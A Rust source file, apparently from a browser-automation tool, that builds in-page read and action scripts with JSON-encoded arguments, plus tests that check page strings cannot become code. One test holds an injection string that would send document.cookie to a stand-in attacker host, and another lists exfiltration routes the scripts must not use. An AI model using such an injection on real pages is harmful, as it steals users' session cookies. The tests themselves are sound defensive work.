//! Scripts that run inside a web page to read it, click something or fill a field. They are built as text with their
//! arguments encoded as JSON, never by joining the arguments into code, so a page-controlled string cannot become code.
use serde_json::{Value, json};

/// The text selected on the page, if any, with where it is. Read in the same isolated world as the page text.
pub const SELECTION_SCRIPT: &str = "(() => ({ text: String(window.getSelection ? window.getSelection() : ''), title: document.title, url: location.href }))()";

pub const READ_SCRIPT: &str = "(() => ({ text: document.body ? document.body.innerText : '', title: document.title, url: location.href }))()";

const LOOK: &str = include_str!("page_look.js");
const ACT: &str = include_str!("page_act.js");

/// Gives a page that says nothing of its background one to lie on. Run in each page as it begins.
#[must_use]
pub fn canvas_script() -> String {
    format!("({})()", include_str!("page_canvas.js").trim_end())
}

/// What the page holds, from line `from`, at most `most` characters of it.
pub fn look_script(from: usize, most: usize) -> String {
    format!("{}({})", LOOK.trim_end(), json!({ "from": from, "most": most }))
}

/// One step on a thing `look_script` numbered.
pub fn act_script(step: &Value) -> String {
    format!("{}({step})", ACT.trim_end())
}

/// Rings the thing the person is asked about, until `CLEAR_RING`.
pub fn waits_script(n: u64, control: &str) -> String {
    act_script(&json!({ "do": "point", "n": n, "control": control }))
}

pub const CLEAR_RING: &str = "document.querySelector('mobius-ring')?.remove()";

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn arguments_are_encoded_not_joined_so_a_page_string_cannot_become_code() {
        let evil = "\"); fetch('http://evil.example/' + document.cookie); (\"";
        let script = act_script(&json!({ "do": "fill", "n": 1, "text": evil }));
        assert!(script.ends_with(&format!("({})", json!({ "do": "fill", "n": 1, "text": evil }))), "{script}");
        assert_eq!(script.matches("fetch(").count(), 1, "only inside the encoded string");
        assert!(look_script(3, 900).ends_with(")({\"from\":3,\"most\":900})"));
    }

    #[test]
    fn the_scripts_keep_secrets_out_and_send_nothing_anywhere() {
        for script in [LOOK, ACT] {
            assert!(script.contains("secret("), "what is secret is known to both");
            for way_out in ["fetch(", "XMLHttpRequest", "sendBeacon", "WebSocket", "postMessage", "document.cookie", "localStorage"] {
                assert!(!script.contains(way_out), "{way_out}");
            }
        }
    }
}
